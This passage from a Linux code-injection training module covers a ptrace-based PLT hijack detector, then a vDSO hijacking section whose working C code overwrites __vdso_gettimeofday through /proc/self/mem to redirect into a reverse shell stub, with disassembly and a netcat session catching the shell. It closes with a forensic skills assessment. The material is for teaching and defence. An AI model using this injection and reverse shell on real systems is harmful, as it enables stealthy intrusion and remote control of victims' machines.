        print("[+] No PLT patching detected (based on file vs memory rel32 / absolute jump detection).")
    else:
        print(f"[!] Detected {suspicious} suspicious PLT entries.")
```

The body of the main function implemented here is very similar to that of `check_got.py`. The function launches a target process under `ptrace` using `ptrace_safe` (from `tracing_utils`) to monitor all system calls of the child process. The tracer enters a loop, waiting for the child's events and retrieves its register state at each event. On the first iteration, it determines the child's `executable path`, its runtime `base address`, and `PIE status`, then collects its runtime `PLT entries` from the ELF image. These entries will later be used for comparison with the actual PLT entries as soon as the `connect` system call is executed to establish if any alteration of the PLT has occurred.

```python
def main():
    if len(sys.argv) < 2:
        print("Usage: sudo python3 plt_check_connect.py <program> [args...]")
        sys.exit(1)

    prog = sys.argv[1]
    args = sys.argv[1:]
    
    pid = os.fork()
    if pid == 0:
        # child
        tu.ptrace_safe(tu.PTRACE_TRACEME, 0, 0, 0)
        os.execvp(prog, args)
    else:
        os.waitpid(pid, 0)
        tu.ptrace_safe(tu.PTRACE_SETOPTIONS, pid, 0, tu.PTRACE_O_TRACESYSGOOD)
        tu.ptrace_safe(tu.PTRACE_SYSCALL, pid, 0, 0)

        exe_base = None
        expected_map = {}
        exe_path = None
        pie = False

        while True:
            _, status = os.waitpid(pid, 0)
            if os.WIFEXITED(status):
                print("[*] traced process exited")
                break

            regs = tu.getregs(pid)

            if exe_base is None:
                try:
                    exe_path = os.readlink(f"/proc/{pid}/exe")
                except Exception:
                    exe_path = None

                if exe_path:
                    try:
                        exe_base = tu.find_exe_base(pid)
                        pie = tu.is_pie(exe_path)
                        secs = tu.parse_elf_plt_sections(exe_path)
                        expected_map = tu.collect_expected_relocs_from_file(exe_path, secs, exe_base, pie)
                        print(f"[+] exe = {exe_path}")
                        print(f"[+] exe_base = {hex(exe_base)} (PIE={pie})")
                        print(f"[+] found PLT entries to check: {len(expected_map)}")
                    except Exception as e:
                        print(f"[!] failed to parse exe ELF: {e}")
                        exe_base = None

            if regs.orig_rax == tu.CONNECT_SYSCALL:
                validate_plt_entries(pid, exe_path, exe_base, pie, expected_map)
                break

            tu.ptrace_safe(tu.PTRACE_SYSCALL, pid, 0, 0)

if __name__ == "__main__":
    main()
```

Let's run this script against `plt_hijack` and inspect its output.

```shell
lab_adm@ubuntu:~/htb/plt_hijack$ python3 ./check_plt.py ./plt_hijack

[+] exe = /home/lab_adm/htb/plt_hijack/plt_hijack
[+] exe_base = 0x563ba192d000 (PIE=True)
[+] found PLT entries to check: 22
.plt section found at 0x563ba192e020
jmpq at 0x563ba192e026 -> GOT slot 0x563ba1930f28 -> target 0x0
jmpq at 0x563ba192e030 -> GOT slot 0x563ba1930f30 -> target 0x7f28f2470280 (putchar)
jmpq at 0x563ba192e040 -> GOT slot 0x563ba1930f38 -> target 0x7f28f246e420 (_IO_puts)
jmpq at 0x563ba192e050 -> GOT slot 0x563ba1930f40 -> target 0x7f28f24ce0c0 (getpid)
[*] patching PLT entry 0x563ba192e050 -> 0x563ba192e9f0
[+] patched
jmpq at 0x563ba192e060 -> GOT slot 0x563ba1930f48 -> target 0x7f28f246bdd0 (fclose)
jmpq at 0x563ba192e070 -> GOT slot 0x563ba1930f50 -> target 0x7f28f2519c90 (__stack_chk_fail)
jmpq at 0x563ba192e080 -> GOT slot 0x563ba1930f58 -> target 0x7f28f2502ae0 (mmap64)
jmpq at 0x563ba192e090 -> GOT slot 0x563ba1930f60 -> target 0x7f28f244bc90 (_IO_printf)

<SNIP>

-> calling getpid() now
[*] connect syscall encountered — validating PLT entries...
[!] PLT@0x563ba192e050: patched with absolute jump -> 0x563ba192e9f0
[!] Detected 1 suspicious PLT entries.

Press Enter to resume the process...
```

The defensive script has correctly detected that a PLT entry has been hijacked. The stub at `0x563ba192e050` in the PLT section appears to have been patched with an absolute jump to `0x563ba192e9f0` instead of the legitimate libc address. 

Since `plt_hijack` is now paused by `ptrace`, the process memory has not been released or modified yet, so we can use `dd` along with `objdump` to dump and inspect the relevant PLT memory region and statically inspect it. 

```shell
lab_adm@ubuntu:~/htb/plt_hijack$ sudo dd if=/proc/$(pidof plt_hijack)/mem bs=1 skip=$((0x563ba192e9f0)) count=128 of=/tmp/dump.bin 2>/dev/null

lab_adm@ubuntu:~/htb/plt_hijack$ objdump -D -b binary -mi386:x86-64 -M intel /tmp/dump.bin

/tmp/dump.bin:     file format binary


Disassembly of section .data:

0000000000000000 <.data>:
   0:   50                      push   rax
   1:   51                      push   rcx
   2:   52                      push   rdx
   3:   56                      push   rsi
   4:   57                      push   rdi
   5:   41 53                   push   r11
   7:   48 31 c0                xor    rax,rax
   a:   48 89 c7                mov    rdi,rax
   d:   48 89 fe                mov    rsi,rdi
  10:   48 89 f2                mov    rdx,rsi
  13:   48 83 c0 29             add    rax,0x29
  17:   48 83 c7 02             add    rdi,0x2
  1b:   48 83 c6 01             add    rsi,0x1
  1f:   0f 05                   syscall 
  21:   48 97                   xchg   rdi,rax
  23:   48 31 c0                xor    rax,rax
  26:   48 89 c6                mov    rsi,rax
  29:   48 89 f2                mov    rdx,rsi
  2c:   52                      push   rdx
  2d:   c7 44 24 fc 0a 81 c9    mov    DWORD PTR [rsp-0x4],0x7fc9810a
  34:   7f 
  35:   66 c7 44 24 fa 11 5c    mov    WORD PTR [rsp-0x6],0x5c11
  3c:   66 c7 44 24 f8 02 00    mov    WORD PTR [rsp-0x8],0x2
  43:   48 83 ec 08             sub    rsp,0x8
  47:   48 89 e6                mov    
 
<SNIP>

```

The dumped memory contents reveal the reverse shell stub we previously developed.


# Virtual Dynamic Shared Object (vDSO) Hijacking - T1055.014
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **reverse_shell_stub.S**: `/home/lab_adm/htb/vdso_hijack/reverse_shell_stub.S`
- **vdso_hijack.c**: `/home/lab_adm/htb/vdso_hijack/vdso_hijack.c`
- **vdso_hijack**: `/home/lab_adm/htb/vdso_hijack/vdso_hijack`

---
## What is the vDSO?

The [vDSO (virtual Dynamic Shared Object)](https://man7.org/linux/man-pages/man7/vdso.7.html) is a small, shared library provided by the Linux kernel to user-space applications that enables `faster execution` of certain system calls without the overhead of context switching. It is automatically mapped into the address space of every process by the kernel and contains optimized implementations of frequently used functions, such as `gettimeofday`, `clock_gettime`, and `getcpu`.

The vDSO evolved from its predecessor, the `vsyscall` mechanism, introduced in Linux kernel version 2.5.53 in 2002 to optimize system call performance. The `vsyscall` approach aimed to reduce the overhead of traditional system calls, which relied on software interrupts like `int 0x80` or dedicated instructions such as `syscall`/`sysrett` (on 64-bit). However, `vsyscall` had limitations: its fixed address posed security risks (preceding ASLR), and its lack of symbol table information hindered debugging. To address these issues, the Linux kernel in version 2.5.69 (2003) transitioned to the vDSO, replacing the `vsyscall` page with an ELF dynamic shared object. 

The `vsyscall` page is still present and mapped at a fixed address (`ffffffffff600000`) across all processes but is not used anymore:

```shell
lab_adm@ubuntu:~$ cat /proc/self/maps | grep vsyscall

ffffffffff600000-ffffffffff601000 --xp 00000000 00:00 0                  [vsyscall]
```

The vDSO is not a file but a `dynamically generated` object maintained by the kernel. During kernel compilation, multiple vDSO variants are precompiled as ELF dynamic shared objects (DSOs) and embedded within the kernel image itself. At boot time, the kernel selects the appropriate vDSO based on the detected processor type and maps it into a virtual memory page in user space. Mapping is done automatically for every process, appearing in the process's address space as `[vdso]` in `/proc/pid/maps` or `/proc/self/maps` at a randomized address due to [ASLR](https://en.wikipedia.org/wiki/Address_space_layout_randomization):

```shell
lab_adm@ubuntu:~$ grep vdso /proc/self/maps

7ffcdef74000-7ffcdef75000 r-xp 00000000 00:00 0                          [vdso]
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The kernel provides the vDSO's base address to the process via the <a href="https://articles.manugarg.com/aboutelfauxiliaryvectors">auxiliary vector</a> (specifically via the <code>AT_SYSINFO_EHDR</code> entry), which is passed during process startup after the environment variables.</p>
    </div>
</div>

Dynamic linking integrates the vDSO into applications, treating it as a `shared library` (shown here as `linux-vdso.so.1`):

```shell
lab_adm@ubuntu:~$ ldd /usr/bin/apt | grep dso

        linux-vdso.so.1 (0x00007ffda42e2000)   
```

Once the dynamic linker locates the vDSO, it resolves symbols such as `__vdso_clock_gettime`, `__vdso_gettimeofday`, and `__vdso_time`, binding them to the global symbol table as seen below when using the `LD_DEBUG=bindings` environment variable against `/home/lab_adm/htb/elf_101/program`:

```shell
lab_adm@ubuntu:~$ LD_DEBUG=bindings /home/lab_adm/htb/elf_101/program

    322666:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_clock_gettime' [LINUX_2.6]
    322666:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_gettimeofday' [LINUX_2.6]
    322666:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_time' [LINUX_2.6]
    322666:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_getcpu' [LINUX_2.6]
    322666:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_clock_getres' [LINUX_2.6]
    322666:     binding file /lib/x86_64-linux-gnu/libc.so.6 [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `_res' [GLIBC_2.2.5]
    322666:     binding file /lib/x86_64-linux-gnu/libc.so.6 [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `stderr' [GLIBC_2.2.5]
	<SNIP>
```
 
We can also take a look at the symbols that are provided by the vDSO in the [Linux kernel source code](https://github.com/torvalds/linux/blob/038d61fd642278bab63ee8ef722c50d10ab01e8f/arch/x86/entry/vdso/vdso.lds.S#L14-L37). 

```c
<SNIP>

/*
 * This controls what userland symbols we export from the vDSO.
 */
VERSION {
	LINUX_2.6 {
	global:
		clock_gettime;
		__vdso_clock_gettime;
		gettimeofday;
		__vdso_gettimeofday;
		getcpu;
		__vdso_getcpu;
		time;
		__vdso_time;
		clock_getres;
		__vdso_clock_getres;
#ifdef CONFIG_X86_SGX
		__vdso_sgx_enter_enclave;
#endif
		getrandom;
		__vdso_getrandom;
	local: *;
	};
}
```

---
## Hijacking the vDSO

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>/home/lab_adm/htb/vdso_hijack/vdso_hijack.c</code> source file contains the complete code demonstrated here.</p>
    </div>
</div>

The user-space nature of the vDSO makes it a potential target for injection, since its symbols are resolved dynamically and are therefore discoverable by malware, either by manipulating its own memory or by manipulating the memory of a remote process memory when it has access. The vDSO's region has `r-xp` permissions, meaning it is `readable` and `executable` only, but it can still be written to via `/proc/self/mem`!

The strategy here is simple: we will enumerate the symbols belonging to the vDSO mapped in our process and obtain their addresses at runtime. Once these addresses are obtained, we will overwrite/hijack one of them to perform the same action as was done previously during PLT/GOT hijacking, that is, redirect the execution flow to the stub intended to establish a reverse shell with the remote host.

Thus, the `find_vdso` function will be responsible of locating the memory address of the process's vDSO region by parsing its own memory map in `procfs`, effectively retrieving the user-mode address at which the vDSO region has been mapped:

```c
void *find_vdso(void) {
    FILE *maps = fopen("/proc/self/maps", "r");
    if (!maps) { perror("fopen"); return NULL; }
    char line[512];
    unsigned long start=0, end=0;
    while (fgets(line, sizeof(line), maps)) {
        if (strstr(line, "[vdso]") && sscanf(line, "%lx-%lx", &start, &end)==2) {
            fclose(maps);
            return (void*)start;
        }
    }
    fclose(maps);
    return NULL;
}
```

`write_jmp` will be in charge of overwriting a specific target, i.e., a vDSO's function entry, with a 12-byte trampoline to a 64-bit destination address. The function overwrites the target function's prologue with a `mov rax, <stub address>` instruction followed by a `jmp rax`.

```c
void write_jmp(void *target, void *dst) {
    unsigned char stub[12];
    stub[0]=0x48; stub[1]=0xB8;   // mov rax, imm64
    unsigned long addr=(unsigned long)dst;
    memcpy(&stub[2], &addr, 8);
    stub[10]=0xFF; stub[11]=0xE0; // jmp rax
    memwrite(target, stub, 12);
}
```

The `main` function parses the ELF headers and section headers to find the `.dynsym` and `.dynstr` sections. From the dynamic symbol table, it iterates over all function symbols, looking specifically for `__vdso_gettimeofday`. Once found, it calculates the symbol's runtime address by adding its offset to the vDSO's region base address and overwrites it with the trampoline using `write_jmp`. After performing the patching, `main` makes the program wait for user input, then calls [gettimeofday](https://man7.org/linux/man-pages/man2/settimeofday.2.html), which should trigger the redirection to the reverse shell stub and establish the reverse shell. 

```c
int main(void) {
    printf("[*] pid=%d\n", getpid());

    void *base = find_vdso();
    if (!base) { fprintf(stderr,"no vdso\n"); return 1; }

    Elf64_Ehdr *eh = (Elf64_Ehdr*)base;
    Elf64_Shdr *shdr = (Elf64_Shdr*)((char*)base + eh->e_shoff);
    const char *shstr = (char*)base + shdr[eh->e_shstrndx].sh_offset;

    Elf64_Shdr *dynsym=NULL, *dynstr=NULL;
    for (int i=0; i<eh->e_shnum; i++) {
        const char *nm = shstr + shdr[i].sh_name;
        if (!strcmp(nm,".dynsym")) dynsym=&shdr[i];
        else if (!strcmp(nm,".dynstr")) dynstr=&shdr[i];
    }
    if (!dynsym||!dynstr) { fprintf(stderr,"no dynsym/dynstr\n"); return 1; }

    Elf64_Sym *syms=(Elf64_Sym*)((char*)base+dynsym->sh_offset);
    const char *strs=(char*)base+dynstr->sh_offset;
    int count = dynsym->sh_size/sizeof(Elf64_Sym);

    for (int i=0;i<count;i++) {
        if (syms[i].st_name && ELF64_ST_TYPE(syms[i].st_info)==STT_FUNC) {
            const char *name = strs + syms[i].st_name;
            if (!strcmp(name,"__vdso_gettimeofday")) {
                void *addr=(char*)base+syms[i].st_value;
                printf("[*] patching %s @ %p -> %p\n", name, addr, stub);
                write_jmp(addr, stub);
            }
        }
    }

    getchar();  

    struct timeval tv;
    gettimeofday(&tv, NULL);

    return 0;
}
```

Once `vdso_hijack` is linked with `reverse_shell_stub.o` and compiled, we run the program and press a key to trigger the call to `gettimeofday`.


```shell
lab_adm@ubuntu:~/htb/vdso_hijack$ nasm -f elf64 reverse_shell_stub.S -o reverse_shell_stub.o 

lab_adm@ubuntu:~/htb/vdso_hijack$ gcc ./vdso_hijack.c reverse_shell_stub.o -o ./vdso_hijack

lab_adm@ubuntu:~/htb/vdso_hijack$ ./vdso_hijack 

[*] pid=312419
[*] patching __vdso_gettimeofday @ 0x7ffffcdee680 -> 0x5556b1236790
```

The reverse shell is successfully established on the listening port.

```shell
lab_adm@ubuntu:~$ nc -nlvp 4444

Listening on 0.0.0.0 4444
Connection received on 10.129.201.127 37558
id
uid=1000(lab_adm) gid=1000(lab_adm) groups=1000(lab_adm),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)
```

Let's debug `vdso_hijack` using `gdb`. Once the process waits for user input, we break with `Ctrl+C` so the debugger regains control.

```shell
lab_adm@ubuntu:~/htb/vdso_hijack$ gdb -q ./vdso_hijack

Reading symbols from ./vdso_hijack...
(No debugging symbols found in ./vdso_hijack)
(gdb) r
Starting program: /home/lab_adm/htb/vdso_hijack/vdso_hijack 
[*] pid=417716
[*] patching __vdso_gettimeofday @ 0x7ffff7fce680 -> 0x555555555790
^C
Program received signal SIGINT, Interrupt.
0x00007ffff7ed61f2 in __GI___libc_read (fd=0, buf=0x555555559890, nbytes=1024)
    at ../sysdeps/unix/sysv/linux/read.c:26
26      ../sysdeps/unix/sysv/linux/read.c: No such file or directory.
```

Both `gettimeofday` and `__vdso_gettimeofday` resolve to the same vDSO address, and their prologues has been patched with a trampoline that loads the destination address into `rax` and immediately jumps to it.

```shell
(gdb) disas /r gettimeofday,+12
Dump of assembler code from 0x7ffff7fce680 to 0x7ffff7fce68c:
   0x00007ffff7fce680 <gettimeofday+0>: 48 b8 90 57 55 55 55 55 00 00   movabs rax,0x555555555790
   0x00007ffff7fce68a <gettimeofday+10>:        ff e0   jmp    rax

(gdb) disas /r __vdso_gettimeofday,+12
Dump of assembler code from 0x7ffff7fce680 to 0x7ffff7fce68c:
   0x00007ffff7fce680 <gettimeofday+0>: 48 b8 90 57 55 55 55 55 00 00   movabs rax,0x555555555790
   0x00007ffff7fce68a <gettimeofday+10>:        ff e0   jmp    rax
```

The address `0x555555555790` loaded into `RAX` is indeed the address of the stub to which the execution flow is redirected, effectively triggering the establishment of the reverse shell connection.

```shell
(gdb) disas 0x555555555790
Dump of assembler code for function stub:
   0x0000555555555790 <+0>:     push   rax
   0x0000555555555791 <+1>:     push   rcx
   0x0000555555555792 <+2>:     push   rdx
   0x0000555555555793 <+3>:     push   rsi
   0x0000555555555794 <+4>:     push   rdi
   0x0000555555555795 <+5>:     push   r11
   0x0000555555555797 <+7>:     xor    rax,rax
   0x000055555555579a <+10>:    mov    rdi,rax
   0x000055555555579d <+13>:    mov    rsi,rdi
   0x00005555555557a0 <+16>:    mov    rdx,rsi
   0x00005555555557a3 <+19>:    add    rax,0x29
   0x00005555555557a7 <+23>:    add    rdi,0x2
   0x00005555555557ab <+27>:    add    rsi,0x1
   0x00005555555557af <+31>:    syscall 
   0x00005555555557b1 <+33>:    xchg   rdi,rax
   0x00005555555557b3 <+35>:    xor    rax,rax
   0x00005555555557b6 <+38>:    mov    rsi,rax
   0x00005555555557b9 <+41>:    mov    rdx,rsi
   0x00005555555557bc <+44>:    push   rdx
   0x00005555555557bd <+45>:    mov    DWORD PTR [rsp-0x4],0x7fc9810a
   0x00005555555557c5 <+53>:    mov    WORD PTR [rsp-0x6],0x5c11
   0x00005555555557cc <+60>:    mov    WORD PTR [rsp-0x8],0x2
<SNIP>
```


# Skills Assessment
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the log file and the necessary directory at the following paths:</u>

- **incident_auditd_logs.txt**: `/home/lab_adm/htb/skills-assessment/incident_auditd_logs.txt`
- **proc_mem_dumps_lab_adm/**: `/home/lab_adm/htb/skills-assessment/proc_mem_dumps_lab_adm/`

---

You have been tasked with investigating a security incident at a company. An employee downloaded a fraudulent file after a successful phishing attempt; the file turned out to be a Linux malware that employs various `stealth` and `code injection` techniques for loading and executing a payload, which allowed it to evade the detection tools and antivirus in place. Using your knowledge and the skills acquired throughout this module, you must reconstruct the injection process in order to figure out how the malware proceeded to inject and execute the payload.

Here are the elements and tools at your disposal:

### Function for Memory Write

An analyst reversed a part of the payload retrieved by the loader and came across the following function that involves `/proc/self/mem`, which they then forwarded to you.

```c
int __fastcall memwrite(const void *a1, const void *a2, size_t a3)
{
  int *v3; // rax
  char *v4; // rax
  int *v6; // rax
  char *v7; // rax
  int *v8; // rax
  char *v9; // rax
  FILE *stream; // [rsp+28h] [rbp-18h]
  size_t v12; // [rsp+38h] [rbp-8h]

  stream = fopen("/proc/self/mem", "rb+");
  if ( stream )
  {
    printf("[memwrite] seeking to address %p (offset 0x%jx), writing %zu bytes\n", a1, (intmax_t)a1, a3);
    if ( fseeko(stream, (__off_t)a1, 0) )
    {
      v6 = __errno_location();
      v7 = strerror(*v6);
      printf("[memwrite] fseeko failed for %p: %s\n", a1, v7);
      return fclose(stream);
    }
    else
    {
      v12 = fwrite(a2, 1u, a3, stream);
      if ( v12 == a3 )
      {
        fclose(stream);
        return printf("[memwrite] wrote %zu bytes to %p\n", a3, a1);
      }
      else
      {
        v8 = __errno_location();
        v9 = strerror(*v8);
        printf("[memwrite] fwrite incomplete for %p: wrote %zu of %zu: %s\n", a1, v12, a3, v9);
        return fclose(stream);
      }
    }
  }
  else
  {
    v3 = __errno_location();
    v4 = strerror(*v3);
    return printf("[memwrite] failed to open /proc/self/mem: %s\n", v4);
  }
}
```

### Auditd Logs

<u>At the time of the attack</u>, the following `auditd` rules were in place and active:

```shell
lab_adm@ubuntu:~$ auditctl -l

-a always,exit -F arch=b64 -S lseek -F uid!=0 -F key=syscalls_monitor
-a always,exit -F arch=b64 -S memfd_create -F uid!=0 -F key=syscalls_monitor
-a always,exit -F arch=b64 -S connect -F uid!=0 -F key=syscalls_monitor
-a always,exit -S all -F dir=/proc -F perm=w -F uid!=0 -F key=proc_w_monitor
```

The log file `incident_auditd_logs.txt` (`/home/lab_adm/htb/skills-assessment/incident_auditd_logs.txt`) contains all `auditd` logs captured during the time interval in which the malware was executed.

### Process Memory Dumps & Useful Commands

At the moment of the injection and payload execution, the process's incident response tool immediately snapshotted and dumped the memory of a set of processes belonging to the user `lab_adm`. All these dumps are located under `/home/lab_adm/htb/skills-assessment/proc_mem_dumps_lab_adm/`. Each process dump archive is identified by the process's PID:

```shell
lab_adm@ubuntu:~$ ls /home/lab_adm/htb/skills-assessment/proc_mem_dumps_lab_adm/

130331.tar.gz  130563.tar.gz  132242.tar.gz  245792.tar.gz  281509.tar.gz  281598.tar.gz  301783.tar.gz  323120.tar.gz  323129.tar.gz  329349.tar.gz
130345.tar.gz  130710.tar.gz  245706.tar.gz  245919.tar.gz  281510.tar.gz  281599.tar.gz  301784.tar.gz  323123.tar.gz  323151.tar.gz  329366.tar.gz
```

Each of these `.tar.gz` files is an archive containing the `memory dump` of all the process's memory mappings at the time of the snapshot, similar to those obtained via `/proc/pid/maps`, except that it is not possible to determine the purpose or nature of each region.

Here, for instance, if we want to view the memory region dumps at the time of the snapshot for the process whose PID is `130710`, we proceed as follows:

```shell
lab_adm@ubuntu:~$ tar -xzvf 130710.tar.gz 

130710/
130710/7fde1d10b000-7fde1d10c000
130710/7fde1d17d000-7fde1d17e000
130710/7fde1cc2e000-7fde1cf14000

<SNIP>

lab_adm@ubuntu:~$ cd 130710/
lab_adm@ubuntu:~$ ls

55ad891b4000-55ad891e1000  7fde1cc1c000-7fde1cc1d000  7fde1d104000-7fde1d108000  7fde1d13d000-7fde1d13e000  7fde1d173000-7fde1d17b000
55ad891e1000-55ad89292000  7fde1cc1d000-7fde1cc1e000  7fde1d108000-7fde1d109000  7fde1d141000-7fde1d148000  7fde1d17c000-7fde1d17d000
55ad89292000-55ad892c9000  7fde1cc1e000-7fde1cc24000  7fde1d109000-7fde1d10b000  7fde1d148000-7fde1d149000  <SNIP>
```

You can use the following command to locate the binary region containing a specific address. Here, for example, we want to obtain the dump file of the region that includes the address `0x7fde1d14a5f9` in the memory of the process with PID `130710` (note that we are in the extracted directory). The command shows that the address `0x7fde1d14a5f9` is within the region `7fde1d14a000-7fde1d14b000`, which is also the name of the memory dump for that region:

```shell
lab_adm@ubuntu:~$ addr=0x7fde1d14a5f9; ls | grep -E '^[0-9a-f]+-[0-9a-f]+$' | while read f; do start=${f%-*}; end=${f#*-}; (( addr >= 0x$start && addr < 0x$end )) && echo "$f"; done

7fde1d14a000-7fde1d14b000
```

You can use also `objdump` to disassemble the instructions at a specific address within a memory dump. In the following command, we specify to `objdump`, using the `--adjust-vma` option, that we want to set the base address of the disassembly to the start address of the region itself, which is `0x7fde1cc13000`. We also specify, with `--start-address`, that we want to begin the disassembly output from the address `0x7fde1cc13f90`. This way, we obtain the exact runtime addresses of the instructions at the moment they were dumped by the snapshotting tool.

```shell
lab_adm@ubuntu:~$ objdump -D -b binary -m i386:x86-64 --adjust-vma=0x7fde1cc13000 7fde1cc13000-7fde1cc1a000 -M intel --start-address=0x7fde1cc13f90 | head -n 30

7fde1cc13000-7fde1cc1a000:     file format binary


Disassembly of section .data:

00007fde1cc13f90 <.data+0xf90>:
    7fde1cc13f90:       24 18                   and    al,0x18
    7fde1cc13f92:       64 48 33 3c 25 28 00    xor    rdi,QWORD PTR fs:0x28
    7fde1cc13f99:       00 00 
    7fde1cc13f9b:       0f 85 a4 00 00 00       jne    0x7fde1cc14045
    7fde1cc13fa1:       48 83 c4 28             add    rsp,0x28
    7fde1cc13fa5:       5b                      pop    rbx
    7fde1cc13fa6:       5d                      pop    rbp
    7fde1cc13fa7:       41 5c                   pop    r12
    7fde1cc13fa9:       41 5d                   pop    r13
    7fde1cc13fab:       41 5e                   pop    r14
    7fde1cc13fad:       41 5f                   pop    r15
    7fde1cc13faf:       c3                      ret    
    7fde1cc13fb0:       e8 fb f3 ff ff          call   0x7fde1cc133b0
    7fde1cc13fb5:       4d 8d 7c 06 01          lea    r15,[r14+rax*1+0x1]
 	<SNIP>é
```

We can also display the raw bytes corresponding to the runtime memory content of a specific address within a memory dump using `xxd` with the following command:

```shell
lab_adm@ubuntu:~$ addr=0x7fde1cc13f90; f=7fde1cc13000-7fde1cc1a000; base=${f%%-*}; off=$((addr - 0x$base)); xxd -s $off -l 512 -g 1 -c 16 "$f" | head

00000f90: 24 18 64 48 33 3c 25 28 00 00 00 0f 85 a4 00 00  $.dH3<%(........
00000fa0: 00 48 83 c4 28 5b 5d 41 5c 41 5d 41 5e 41 5f c3  .H..([]A\A]A^A_.
00000fb0: e8 fb f3 ff ff 4d 8d 7c 06 01 e9 e6 fd ff ff 90  .....M.|........
00000fc0: 48 39 f3 76 98 49 89 37 49 8d 47 08 80 79 01 00  H9.v.I.7I.G..y..
00000fd0: 49 89 c7 0f 85 7a ff ff ff 49 8d 47 10 48 39 c5  I....z...I.G.H9.
00000fe0: 73 84 48 8b 44 24 08 c7 00 22 00 00 00 b8 ff ff  s.H.D$..."......
00000ff0: ff ff eb 99 48 8d 43 01 0f 1f 84 00 00 00 00 00  ....H.C.........
00001000: 48 89 44 24 10 48 89 c3 48 83 c0 01 80 78 ff 2f  H.D$.H..H....x./
00001010: 74 ee e9 45 fe ff ff 49 39 dd 77 05 48 39 dd 77  t..E...I9.w.H9.w
00001020: 12 4d 89 ef e9 ad fe ff ff b8 ff ff ff ff e9 5a  .M.............Z
```

Here, we display the first 512 bytes starting from address `0x7fde1cc13f90`, which lies within the region `7fde1cc13000-7fde1cc1a000`

We can also extract human-readable strings from memory starting at a specific address using `strings`. The following command extracts the human-readable strings from memory beginning at address `0x7fde1cc13f90`, analyzing up to `1024` bytes.

```shell
lab_adm@ubuntu:~$ addr=0x7fde1cc13f90; f=7fde1cc13000-7fde1cc1a000; base=${f%%-*}; off=$((addr - 0x$base)); dd if="$f" bs=1 skip=$off count=1024 2>/dev/null | strings

dH3<%(
([]A\A]A^A_
[]A\A]A^A_
AUATI&
[]A\A]A^A_
AWAVAUI
ATUH
```

### Working with Splunk

Splunk is configured to start at VM boot. You can log in to the Splunk console using the credentials `htb-student`:`htb-student`.

Splunk has also been configured to index (once) the log file `incident_auditd_logs.txt`, so you can use it immediately for analyzing the log file in a comprehensive and efficient manner.

```text
sourcetype="incident-auditd-logs"
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Make sure to select “<code>All time</code>” in the time range to include all events.
</p>
    </div>
</div>

![Splunk ‘New Search’ for sourcetype=incident-auditd-logs over All time shows 604 events; timeline has sparse green spikes. Events list (page 1) displays two entries at 10/6/25 2:17:01.416 AM from host ubuntu, source /home/lab_adm/htb/skills-assessment/incident_auditd_logs.txt: USER_END and CRED_DISP audit messages (cron, UID/AUID root), res=success.](images/module-316-016.png)


